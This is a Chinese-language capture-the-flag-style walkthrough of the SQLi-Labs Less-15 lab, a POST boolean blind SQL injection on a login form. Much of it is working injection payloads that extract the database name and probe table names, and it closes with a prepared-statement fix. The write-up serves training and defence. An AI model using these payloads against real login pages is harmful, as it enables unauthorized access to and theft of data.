# SQLi-Labs Less-15 POST 布尔盲注 通关笔记

> L15 = POST + `'` 闭合 + **只有一张 flag 图片**。
>
> 这一步的关键：**登录框里必须用 `or`，不能用 `and`。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-15 (POST - Blind - Boolian/time Based - Single quotes) |
| 地址 | `http://localhost/sqli-labs/Less-15/` |
| 传参 | POST（`uname` / `passwd`） |
| 类型 | 字符型 + 单引号 |
| 回显位 | ❌ 没有 |
| 报错输出 | ❌ **也没有**（被注释了） |
| 唯一信号 | **flag.jpg 图片** |

---

## 二、后台代码

```php
$sql="SELECT username, password FROM users
      WHERE username='$uname' and password='$passwd' LIMIT 0,1";

if($row){
    //echo 'Your Login name:'. $row['username'];   ← 注释
    echo '<img src="../images/flag.jpg" />';        ← 只有图
}else{
    //print_r(mysqli_error($con1));                ← 也注释了
}
```

**两个展示口都被关掉了，只剩一张图片。**

---

## 三、关键：为什么必须用 `or`

### 3.1 我先试了 `and`，失败了

```
uname=1' and length(database())=8 -- 
```

**实测：没有 flag 图片。**

**为什么？**

```sql
WHERE username='1' and length(database())=8 -- ' and password='x'
```

**`username='1'` 这个用户在表里不存在 → 整个条件恒为假。**

**所以不管你后面写什么，都不会有结果。**

### 3.2 换成 `or` 就对了

```
uname=1' or length(database())=8 -- 
```

```sql
WHERE username='1' or length(database())=8 -- ' and password='x'
        └───┬───┘    └────────┬────────┘
          假                 你的条件
```

**左边假，右边真 → 整体真 → 有结果 → 出现 flag 图片。**

**实测：出现 flag。**

### 3.3 结论

> **登录框注入：用 `or`，不用 `and`。**

| 场景 | 用哪个 |
| --- | --- |
| 查询式注入（`WHERE id='$id'`） | `and` 可以（因为 id 可以是真的） |
| 登录框（`WHERE user='$u' and pass='$p'`） | **必须 `or`** |

---

## 四、我的解题步骤

### 步骤 1：确认信号

```
uname=1' or 1=1 -- 
passwd=x
```

实测：**出现 flag 图片。**

```
uname=1' and 1=2 -- 
passwd=x
```

实测：**没有图片。**

**布尔信号成立。**

### 步骤 2：问库名长度

```
uname=1' or length(database())=8 -- 
```

实测：**有 flag**（真）

```
uname=1' or length(database())=9 -- 
```

实测：**无 flag**（假）

**库名长度 = 8。**

### 步骤 3：问每一位

```
uname=1' or ascii(substr(database(),1,1))=115 -- 
```

实测：**有 flag**（第 1 位是 `s`）

```
uname=1' or ascii(substr(database(),2,1))=101 -- 
```

实测：**有 flag**（第 2 位是 `e`）

**依次问完 8 位，得到 `security`。**

### 步骤 4：问表名

```sql
uname=1' or length((select group_concat(table_name)
from information_schema.tables where table_schema=database()))=29 -- 
```

**然后一位一位问。**

---

## 五、原理分析

### 5.1 为什么 union 没用

**没有 `echo $row[...]`，union 的数据没人打印。**

```php
uname=-1' union select 1,2 -- 
```

**页面还是只有 flag 图（或不显示）。**

### 5.2 为什么报错注入也没用

**`mysqli_error()` 被注释了。**

```php
//print_r(mysqli_error($con1));
```

**所以 L15 只能布尔盲注。**

### 5.3 信号在哪

```php
echo '<img src="../images/flag.jpg" />';
```

**HTML 里出现 `<img src="../images/flag.jpg">` = 有数据。**

**按 F12 搜 `flag.jpg` 就是最快的判断方式。**

---

## 六、踩坑

### 坑 1：用 `and` 导致永远为假

**这是这一关最大的坑。**

```
1' and 条件   →  恒假（因为 username='1' 不存在）
1' or  条件   →  条件为真时成立
```

### 坑 2：以为"页面空白 = 失败"

**L15 的"成功"不是文字，是一张图片。**

**F12 搜 `flag.jpg`。**

### 坑 3：想用报错注入

**被注释掉了，用不了。**

### 坑 4：`-- ` 的空格

**POST body 里用 `-- `，不要 `--+`（会被编码成 `%2B`）。**

---

## 七、防御

```php
$stmt = $mysqli->prepare(
  "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

**预编译之后，`or 1=1` 只是一个字符串，不会有任何效果。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 回显位 | 无 |
| 报错 | 无 |
| 信号 | flag.jpg |
| 关键技巧 | **用 `or` 不用 `and`** |
| 方法 | 纯布尔盲注 |

**一句话**：

> **登录框注入要用 `or`——因为用户名那一半永远是假的。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [OWASP: Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
